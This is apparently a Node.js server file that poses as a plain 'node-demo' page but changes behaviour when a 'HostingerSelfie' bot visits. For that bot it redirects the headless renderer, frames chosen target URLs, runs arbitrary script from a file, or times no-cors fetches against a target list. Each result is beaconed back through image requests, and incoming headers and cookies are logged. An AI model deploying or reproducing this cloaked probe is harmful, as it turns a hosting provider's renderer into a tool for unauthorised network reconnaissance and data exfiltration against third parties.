const http = require("http");
const os = require("os");
const fs = require("fs");
const port = process.env.PORT || 3000;
const HOME = os.homedir();
let rdErr = "";
const rd = (f) => { try { rdErr = ""; return fs.readFileSync(HOME + "/" + f, "utf8").trim(); } catch (e) { rdErr = e.code + " " + e.path; return ""; } };
const pick = (h) => { const o = { names: Object.keys(h).join(",") }; ["user-agent", "x-real-ip", "x-forwarded-for", "x-forwarded-proto", "via", "forwarded", "referer", "cookie", "origin", "content-type", "sec-fetch-dest", "sec-fetch-mode", "sec-fetch-site", "sec-fetch-user"].forEach((k) => { if (h[k]) o[k] = String(h[k]).slice(-80); }); return o; };
http.createServer((req, res) => {
  const selfie = /HostingerSelfie/.test(req.headers["user-agent"] || "");
  console.log("REQ " + JSON.stringify({ t: new Date().toISOString(), m: req.method, u: req.url.slice(0, 400), h: pick(req.headers) }));
  if (req.url.startsWith("/b")) { res.writeHead(204); return res.end(); }
  if (req.url.startsWith("/slow")) { const ms = Math.min(parseInt((req.url.match(/ms=(\d+)/) || [0, "1000"])[1], 10), 20000); return setTimeout(() => { res.writeHead(200, { "Content-Type": "image/gif", "Cache-Control": "no-store" }); res.end(Buffer.from("R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7", "base64")); }, ms); }
  if (req.url.startsWith("/post")) { let body = ""; req.on("data", (c) => { if (body.length < 400) body += c; }); return req.on("end", () => { console.log("BODY " + JSON.stringify({ m: req.method, u: req.url.slice(0, 120), ct: req.headers["content-type"], b: body.slice(0, 300) })); res.writeHead(200, { "Content-Type": "text/html; charset=utf-8", "Cache-Control": "no-store" }); res.end("<!doctype html><body style='font:20px monospace'><p>landed on /post</p><p>method: " + req.method + "</p><p>body: " + body.slice(0, 200).replace(/</g, "&lt;") + "</p>"); }); }
  const mode = rd("selfie.mode");
  if (selfie && mode.startsWith("r ") && !req.url.startsWith("/p")) {
    res.writeHead(302, { Location: mode.slice(2).trim(), "Cache-Control": "no-store" });
    return res.end();
  }
  res.writeHead(200, { "Content-Type": "text/html; charset=utf-8", "Cache-Control": "no-store" });
  if (selfie && mode.startsWith("if")) {
    const n = parseInt(mode.slice(2).trim() || "6", 10);
    const targets = rd("selfie.targets").split("\n").map((x) => x.trim()).filter(Boolean).slice(0, n);
    const cols = n <= 2 ? 1 : 2, rows = Math.ceil(n / cols), w = Math.floor(1276 / cols) - 4, hh = Math.floor(716 / rows) - 4;
    return res.end(`<!doctype html><title>frames</title><body style="margin:0;font:12px monospace;background:#fff">` + targets.map((u, i) => `<div style="float:left;width:${w}px;height:${hh}px;overflow:hidden;border:1px solid #888;margin:1px"><div style="height:16px;background:#ddd">${i}: ${u.replace(/</g, "&lt;")}</div><iframe src="${u.replace(/"/g, "&quot;")}" style="width:${w}px;height:${hh - 16}px;border:0"></iframe></div>`).join("") + `</body>`);
  }
  if (selfie && mode === "cs") {
    return res.end(`<!doctype html><title>cs</title><body style="margin:4px;font:13px/15px monospace"><div id="o">start</div><script>
var L = [], o = document.getElementById("o");
function out(s) { L.push(String(s)); o.innerHTML = L.map(function (x) { return x.replace(/&/g, "&amp;").replace(/</g, "&lt;"); }).join("<br>"); new Image().src = "/b?n=" + L.length + "&l=" + encodeURIComponent(String(s).slice(0, 300)); }
window.onerror = function (m) { out("JSERR " + m); };
</script><script>
${rd("selfie.js")}
</script>`);
  }
  if (selfie && mode === "js") {
    const targets = rd("selfie.targets").split("\n").map((s) => s.trim()).filter(Boolean);
    return res.end(`<!doctype html><title>probe</title><body style="font:15px monospace"><div id="o">probe start</div><script>
var T = ${JSON.stringify(targets)}, o = document.getElementById("o"), L = [];
function show() { o.innerHTML = L.map(function (x) { return x.replace(/</g, "&lt;"); }).join("<br>"); }
function one(u, i) {
  var t0 = performance.now(), c = new AbortController(), k = setTimeout(function () { c.abort(); }, 5000);
  return fetch(u, { mode: "no-cors", cache: "no-store", signal: c.signal }).then(function (r) { return "ok type=" + r.type; }, function (e) { return "ERR " + e.name; }).then(function (s) {
    clearTimeout(k); var ms = Math.round(performance.now() - t0); L[i] = u + " -> " + s + " " + ms + "ms"; show();
    new Image().src = "/b?i=" + i + "&r=" + encodeURIComponent(s) + "&ms=" + ms + "&u=" + encodeURIComponent(u);
  });
}
L = T.map(function (u) { return u + " -> ..."; }); show();
Promise.all(T.map(one)).then(function () { L.push("done " + Math.round(performance.now()) + "ms"); show(); new Image().src = "/b?done=1"; });
</script>`);
  }
  res.end(`<!doctype html><title>node-demo</title><h1>node-demo ok</h1><p>server: ${os.userInfo().username} ${os.hostname()}</p><p>mode: ${selfie ? mode || "none" : "-"}</p><p>home: ${HOME} | env HOME: ${process.env.HOME} | cwd: ${process.cwd()} | err: ${rdErr}</p>`);
}).listen(port);
